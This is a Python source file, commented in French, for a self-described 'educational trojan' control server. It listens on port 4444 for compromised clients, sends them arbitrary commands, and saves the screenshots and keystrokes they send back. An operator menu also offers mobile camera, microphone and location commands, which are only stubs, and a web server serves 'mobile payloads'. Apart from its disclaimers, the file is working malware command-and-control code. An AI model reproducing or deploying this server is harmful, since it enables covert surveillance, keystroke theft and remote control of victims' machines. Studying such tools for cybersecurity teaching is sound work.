#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
TROJAN EDUCATIF - SERVEUR DE CONTROLE (owner.exe)
=================================================
ATTENTION: CECI EST UN OUTIL EDUCATIF UNIQUEMENT!
Ce programme est créé à des fins d'enseignement en cybersécurité.
NE PAS UTILISER À DES FINS MALVEILLANTES!

Auteur: Démonstration éducative
Objectif: Comprendre le fonctionnement des trojans
"""

import socket
import threading
import json
import time
import os
import base64
import http.server
import socketserver
import urllib.parse
from datetime import datetime
import webbrowser

class MobileWebServer:
    """Serveur web pour servir les payloads mobiles"""
    
    def __init__(self, port=8080):
        self.port = port
        self.httpd = None
        
    def start_web_server(self):
        """Démarre le serveur web pour les clients mobiles"""
        try:
            # Répertoire contenant les fichiers mobiles
            mobile_dir = os.path.join(os.path.dirname(os.path.dirname(__file__)), "mobile")
            if not os.path.exists(mobile_dir):
                os.makedirs(mobile_dir)
                
            os.chdir(mobile_dir)
            
            handler = http.server.SimpleHTTPRequestHandler
            self.httpd = socketserver.TCPServer(("", self.port), handler)
            
            print(f"🌐 [SERVEUR WEB] Démarré sur http://localhost:{self.port}")
            print(f"📱 Page mobile: http://localhost:{self.port}/mobile_demo.html")
            
            # Démarrer dans un thread séparé
            web_thread = threading.Thread(target=self.httpd.serve_forever)
            web_thread.daemon = True
            web_thread.start()
            
            return True
            
        except Exception as e:
            print(f"❌ Erreur serveur web: {e}")
            return False
            
    def stop_web_server(self):
        """Arrête le serveur web"""
        if self.httpd:
            self.httpd.shutdown()
            print("🛑 Serveur web arrêté")

class TrojanServer:
    def __init__(self, host='0.0.0.0', port=4444, web_port=8080):
        self.host = host
        self.port = port
        self.web_port = web_port
        self.clients = {}
        self.mobile_clients = {}
        self.server_socket = None
        self.web_server = None
        self.running = False
        
    def start_server(self):
        """Démarre le serveur d'écoute"""
        try:
            # Démarrer le serveur principal (clients desktop)
            self.server_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self.server_socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            self.server_socket.bind((self.host, self.port))
            self.server_socket.listen(5)
            self.running = True
            
            # Démarrer le serveur web (clients mobiles)
            self.web_server = MobileWebServer(self.web_port)
            web_started = self.web_server.start_web_server()
            
            print(f"🎯 [SERVEUR EDUCATIF] Écoute sur {self.host}:{self.port}")
            if web_started:
                print(f"📱 [SERVEUR MOBILE] Web sur http://localhost:{self.web_port}")
            print("⚠️  ATTENTION: CECI EST UN OUTIL EDUCATIF UNIQUEMENT!")
            print("📚 Objectif: Comprendre le fonctionnement des trojans")
            print("-" * 60)
            
            while self.running:
                try:
                    client_socket, addr = self.server_socket.accept()
                    client_id = f"client_{len(self.clients)}"
                    
                    self.clients[client_id] = {
                        'socket': client_socket,
                        'address': addr,
                        'connected_at': datetime.now().strftime('%Y-%m-%d %H:%M:%S')
                    }
                    
                    print(f"✅ Nouvelle connexion: {client_id} depuis {addr}")
                    
                    # Créer un thread pour gérer ce client
                    client_thread = threading.Thread(
                        target=self.handle_client,
                        args=(client_id, client_socket)
                    )
                    client_thread.daemon = True
                    client_thread.start()
                    
                except socket.error as e:
                    if self.running:
                        print(f"❌ Erreur serveur: {e}")
                        
        except Exception as e:
            print(f"❌ Erreur de démarrage: {e}")
            
    def handle_client(self, client_id, client_socket):
        """Gère les communications avec un client"""
        try:
            while self.running:
                data = client_socket.recv(4096).decode('utf-8')
                if not data:
                    break
                    
                try:
                    message = json.loads(data)
                    self.process_message(client_id, message)
                except json.JSONDecodeError:
                    print(f"⚠️  Message invalide de {client_id}: {data}")
                    
        except Exception as e:
            print(f"❌ Erreur avec {client_id}: {e}")
        finally:
            self.disconnect_client(client_id)
            
    def process_message(self, client_id, message):
        """Traite les messages reçus des clients"""
        msg_type = message.get('type', '')
        
        if msg_type == 'system_info':
            print(f"🖥️  [{client_id}] Info système reçue:")
            print(f"   • OS: {message.get('os', 'Inconnu')}")
            print(f"   • Utilisateur: {message.get('user', 'Inconnu')}")
            print(f"   • IP: {message.get('ip', 'Inconnu')}")
            
        elif msg_type == 'file_list':
            print(f"📁 [{client_id}] Liste de fichiers reçue: {len(message.get('files', []))} fichiers")
            
        elif msg_type == 'screenshot':
            self.save_screenshot(client_id, message.get('data', ''))
            
        elif msg_type == 'keylog':
            self.log_keystrokes(client_id, message.get('keys', ''))
            
        elif msg_type == 'heartbeat':
            print(f"💓 [{client_id}] Heartbeat - Client actif")
            
    def save_screenshot(self, client_id, screenshot_data):
        """Sauvegarde une capture d'écran (démonstration)"""
        if screenshot_data:
            filename = f"screenshot_{client_id}_{int(time.time())}.png"
            filepath = os.path.join("captures", filename)
            
            os.makedirs("captures", exist_ok=True)
            
            try:
                with open(filepath, 'wb') as f:
                    f.write(base64.b64decode(screenshot_data))
                print(f"📸 [{client_id}] Capture d'écran sauvée: {filename}")
            except Exception as e:
                print(f"❌ Erreur sauvegarde capture: {e}")
                
    def log_keystrokes(self, client_id, keys):
        """Enregistre les frappes clavier (démonstration)"""
        if keys:
            log_file = f"keylog_{client_id}.txt"
            with open(log_file, 'a', encoding='utf-8') as f:
                timestamp = datetime.now().strftime('%Y-%m-%d %H:%M:%S')
                f.write(f"[{timestamp}] {keys}\n")
            print(f"⌨️  [{client_id}] Frappes enregistrées: {keys[:50]}...")
            
    def send_command(self, client_id, command):
        """Envoie une commande à un client spécifique"""
        if client_id in self.clients:
            try:
                cmd_data = json.dumps({'command': command})
                self.clients[client_id]['socket'].send(cmd_data.encode('utf-8'))
                print(f"📤 Commande envoyée à {client_id}: {command}")
            except Exception as e:
                print(f"❌ Erreur envoi commande: {e}")
        else:
            print(f"❌ Client {client_id} introuvable")
            
    def list_clients(self):
        """Affiche la liste des clients connectés"""
        print("\n📊 CLIENTS CONNECTÉS:")
        print("-" * 40)
        if not self.clients:
            print("Aucun client connecté")
        else:
            for client_id, info in self.clients.items():
                print(f"• {client_id}: {info['address']} (connecté à {info['connected_at']})")
        print()
        
    def disconnect_client(self, client_id):
        """Déconnecte un client"""
        if client_id in self.clients:
            try:
                self.clients[client_id]['socket'].close()
                del self.clients[client_id]
                print(f"🔌 Client {client_id} déconnecté")
            except Exception as e:
                print(f"❌ Erreur déconnexion: {e}")
                
    def interactive_mode(self):
        """Mode interactif pour contrôler le serveur"""
        commands_help = """
🎮 COMMANDES DISPONIBLES:

📊 GESTION:
• list          - Lister tous les clients connectés  
• help          - Afficher cette aide
• quit          - Arrêter le serveur

💻 CLIENTS DESKTOP:
• cmd <id>      - Envoyer commande à un client
• screenshot <id> - Demander capture d'écran
• keylog <id>   - Activer keylogger

📱 CLIENTS MOBILES:
• mobile        - Ouvrir la page mobile dans le navigateur
• camera <id>   - Demander accès caméra mobile
• mic <id>      - Demander accès microphone mobile  
• location <id> - Demander géolocalisation mobile
• storage <id>  - Analyser stockage mobile
• battery <id>  - Obtenir info batterie mobile

🌐 SERVEURS:
• webserver     - Statut du serveur web mobile
• clients       - Détails de tous les clients
        """
        
        print(commands_help)
        
        while self.running:
            try:
                cmd = input("👑 [OWNER] > ").strip().lower()
                
                if cmd == 'quit':
                    self.stop_server()
                    break
                elif cmd == 'list':
                    self.list_clients()
                elif cmd == 'help':
                    print(commands_help)
                elif cmd.startswith('cmd '):
                    parts = cmd.split(' ', 1)
                    if len(parts) == 2:
                        client_id = parts[1]
                        command = input(f"Commande pour {client_id}: ")
                        self.send_command(client_id, command)
                elif cmd.startswith('screenshot '):
                    client_id = cmd.split(' ')[1]
                    self.send_command(client_id, 'screenshot')
                elif cmd.startswith('keylog '):
                    client_id = cmd.split(' ')[1]
                    self.send_command(client_id, 'start_keylog')
                elif cmd == 'mobile':
                    self.open_mobile_page()
                elif cmd.startswith('camera '):
                    client_id = cmd.split(' ')[1]
                    self.send_mobile_command(client_id, 'access_camera')
                elif cmd.startswith('mic '):
                    client_id = cmd.split(' ')[1]
                    self.send_mobile_command(client_id, 'record_audio')
                elif cmd.startswith('location '):
                    client_id = cmd.split(' ')[1]
                    self.send_mobile_command(client_id, 'get_location')
                elif cmd.startswith('storage '):
                    client_id = cmd.split(' ')[1]
                    self.send_mobile_command(client_id, 'get_storage')
                elif cmd.startswith('battery '):
                    client_id = cmd.split(' ')[1]
                    self.send_mobile_command(client_id, 'get_battery')
                elif cmd == 'webserver':
                    self.show_webserver_status()
                elif cmd == 'clients':
                    self.show_detailed_clients()
                else:
                    print("❌ Commande inconnue. Tapez 'help' pour l'aide.")
                    
            except KeyboardInterrupt:
                self.stop_server()
                break
            except Exception as e:
                print(f"❌ Erreur: {e}")
                
    def open_mobile_page(self):
        """Ouvre la page mobile dans le navigateur"""
        try:
            url = f"http://localhost:{self.web_port}/mobile_demo.html"
            webbrowser.open(url)
            print(f"🌐 Page mobile ouverte: {url}")
        except Exception as e:
            print(f"❌ Erreur ouverture navigateur: {e}")
            print(f"📱 Ouvrez manuellement: http://localhost:{self.web_port}/mobile_demo.html")
            
    def send_mobile_command(self, client_id, command):
        """Envoie une commande à un client mobile (simulation)"""
        print(f"📱 Commande mobile envoyée à {client_id}: {command}")
        print("💡 Note: Les clients mobiles utilisent WebSocket - fonctionnalité à implémenter")
        
    def show_webserver_status(self):
        """Affiche le statut du serveur web"""
        print("\n🌐 STATUT SERVEUR WEB:")
        print("-" * 30)
        if self.web_server:
            print(f"✅ Serveur web actif sur port {self.web_port}")
            print(f"📱 URL mobile: http://localhost:{self.web_port}/mobile_demo.html")
            print(f"📁 Répertoire: {os.path.join(os.path.dirname(os.path.dirname(__file__)), 'mobile')}")
        else:
            print("❌ Serveur web non démarré")
        print()
        
    def show_detailed_clients(self):
        """Affiche les détails de tous les clients"""
        print("\n📊 DÉTAILS DES CLIENTS:")
        print("=" * 50)
        
        # Clients desktop
        if self.clients:
            print("💻 CLIENTS DESKTOP:")
            for client_id, info in self.clients.items():
                print(f"   • {client_id}")
                print(f"     └─ Adresse: {info['address']}")
                print(f"     └─ Connecté: {info['connected_at']}")
                print()
        else:
            print("💻 Aucun client desktop connecté")
            
        # Clients mobiles (simulation)  
        print("📱 CLIENTS MOBILES:")
        print("   💡 Ouvrez la page mobile pour voir les connexions")
        print(f"   🌐 http://localhost:{self.web_port}/mobile_demo.html")
        print()

    def stop_server(self):
        """Arrête le serveur"""
        print("\n🛑 Arrêt du serveur...")
        self.running = False
        
        # Fermer toutes les connexions clients
        for client_id in list(self.clients.keys()):
            self.disconnect_client(client_id)
            
        # Arrêter le serveur web
        if self.web_server:
            self.web_server.stop_web_server()
            
        if self.server_socket:
            self.server_socket.close()
            
        print("✅ Serveur arrêté")

def main():
    """Fonction principale"""
    print("=" * 60)
    print("🎯 TROJAN EDUCATIF - SERVEUR DE CONTROLE")
    print("=" * 60)
    print("⚠️  AVERTISSEMENT: OUTIL EDUCATIF UNIQUEMENT!")
    print("📚 Objectif: Formation en cybersécurité")
    print("🔒 Usage: Comprendre les techniques des malwares")
    print("❌ NE PAS UTILISER À DES FINS MALVEILLANTES!")
    print("=" * 60)
    
    # Créer et démarrer le serveur
    server = TrojanServer()
    
    # Démarrer le serveur dans un thread séparé
    server_thread = threading.Thread(target=server.start_server)
    server_thread.daemon = True
    server_thread.start()
    
    time.sleep(1)  # Laisser le temps au serveur de démarrer
    
    # Mode interactif
    server.interactive_mode()

if __name__ == "__main__":
    main()